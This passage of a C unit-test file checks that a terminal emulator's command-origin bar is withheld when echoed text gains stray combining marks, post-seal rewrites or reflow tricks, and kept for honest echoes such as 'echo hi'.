    ASSERT_EQ(slot, 0);
    /* Control: an untouched run survives the same resize. */
    ASSERT_EQ(2, f3_run("", &slot));
    TEST_END();
}

/* Marks tightening: a combining mark on the run's cells is text the command
 * did not have, unless the command itself held a zero-width codepoint. */
int test_origin_stray_combining_mark_gets_no_bar(void)
{
    TEST_BEGIN();
    TermOriginRun runs[MAXRUNS];
    Terminal *t = term_init(6, 40, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "a=b");
    feed(t, "a=\xcc\xb8" "b");
    ASSERT_EQ(runs_of(t, runs), 0);            /* the open check refuses it */
    feed(t, "\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, 0);
    ASSERT_EQ(ring_count(t, id), 0);
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    /* The same command with no mark still gets its bar. */
    t = term_init(6, 40, 10);
    feed(t, "$ ");
    id = term_origin_stamp(t, "a=b");
    feed(t, "a=b");
    ASSERT_EQ(runs_of(t, runs), 1);
    feed(t, "\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, id);
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    /* A command that carries a mark itself keeps its bar. */
    t = term_init(6, 40, 10);
    feed(t, "$ ");
    id = term_origin_stamp(t, "echo e\xcc\x81");
    feed(t, "echo e\xcc\x81\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, id);
    term_free(t);
    TEST_END();
}

/* Marks written after the seal (review of 2026-12-12, Fable): the print covers
 * each counted cell's combining marks, so marks written on a row that carries
 * no id, or on a cell the hooks do not see, cannot ride a reflow into the run. */

/* Stamp `cmd`, echo `echo`, seal. */
static uint16_t mark_seal(Terminal *t, const char *pre, const char *cmd, const char *echo)
{
    feed(t, pre);
    uint16_t id = term_origin_stamp(t, cmd);
    feed(t, echo);
    feed(t, "\r\n");
    term_origin_seal(t);
    return id;
}

/* Runs drawn after each of the widths in `w` (0 ends the list); -1 if a resize fails. */
static int bars_after(Terminal *t, const int *w)
{
    TermOriginRun runs[MAXRUNS];
    int n = 0;
    for (; *w; w++) {
        if (!term_resize(t, 10, *w)) return -1;
        n += runs_of(t, runs);
    }
    return n;
}

int test_origin_marks_on_blank_cells_after_seal_no_bar(void)
{
    TEST_BEGIN();
    static const int w40[] = { 40, 0 }, w15[] = { 15, 0 };
    Terminal *t = term_init(10, 20, 100);
    mark_seal(t, "$ ", "echo hi", "echo hi");
    feed(t, "\x1b[1;20H  \xcd\xac \xcd\xab");
    ASSERT_EQ(bars_after(t, w40), 0);
    term_free(t);
    t = term_init(10, 20, 100);
    mark_seal(t, "$ ", "echo hi", "echo hi");
    feed(t, "\x1b[1;20H  \xcd\xac \xcd\xab");
    ASSERT_EQ(bars_after(t, w15), 0);
    term_free(t);
    TEST_END();
}

int test_origin_marks_after_erase_and_rewrite_no_bar(void)
{
    TEST_BEGIN();
    static const int w40[] = { 40, 0 };
    Terminal *t = term_init(10, 20, 100);
    feed(t, "x\r\n");
    mark_seal(t, "$ ", "echo hi", "echo hi");
    feed(t, "\x1b[1;1H\x1b[2K \xcd\xac \xcd\xab\x1b[1;20H $");
    ASSERT_EQ(bars_after(t, w40), 0);
    term_free(t);
    TEST_END();
}

int test_origin_mark_inside_wrapped_echo_no_bar(void)
{
    TEST_BEGIN();
    static const int w60[] = { 60, 0 };
    Terminal *t = term_init(10, 20, 100);
    mark_seal(t, "$ ", "echo abcdefghijklmnopqrstu", "echo abcdefghijklmnopqrstu");
    feed(t, "\x1b[2;1H\x1b[M");
    feed(t, "\x1b[1;20Hmn\xcc\xb6opqrstu");
    ASSERT_EQ(bars_after(t, w60), 0);
    term_free(t);
    TEST_END();
}

int test_origin_honest_echo_keeps_bar_through_resizes(void)
{
    TEST_BEGIN();
    static const int ws[] = { 40, 15, 20, 0 };
    Terminal *t = term_init(10, 20, 100);
    mark_seal(t, "$ ", "echo hi", "echo hi");
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    for (const int *w = ws; *w; w++) {
        ASSERT_TRUE(term_resize(t, 10, *w));
        ASSERT_EQ(runs_of(t, runs), 1);
    }
    term_free(t);
    TEST_END();
}

int test_origin_marks_in_command_match_exactly(void)
{
    TEST_BEGIN();
    TermOriginRun runs[MAXRUNS];
    const char *cmd = "a\xcc\xb6" "b";
    Terminal *t = term_init(10, 40, 100);
    mark_seal(t, "$ ", cmd, cmd);
    ASSERT_EQ(runs_of(t, runs), 1);               /* honest: keeps the bar */
    ASSERT_TRUE(term_resize(t, 10, 15));
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    t = term_init(10, 40, 100);                   /* a different mark */
    mark_seal(t, "$ ", cmd, "a\xcc\xb7" "b");
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    t = term_init(10, 40, 100);                   /* an extra mark */
    mark_seal(t, "$ ", cmd, "a\xcc\xb6\xcc\xb7" "b");
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    t = term_init(10, 40, 100);                   /* the mark on the other letter */
    mark_seal(t, "$ ", cmd, "a" "b\xcc\xb6");
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    t = term_init(10, 40, 100);                   /* a mark the command lacks */
    mark_seal(t, "$ ", "ab", "a\xcc\xb6" "b");
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    t = term_init(10, 40, 100);                   /* a mark on the prompt */
    mark_seal(t, "$\xcc\xb6 ", "ab", "ab");
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}
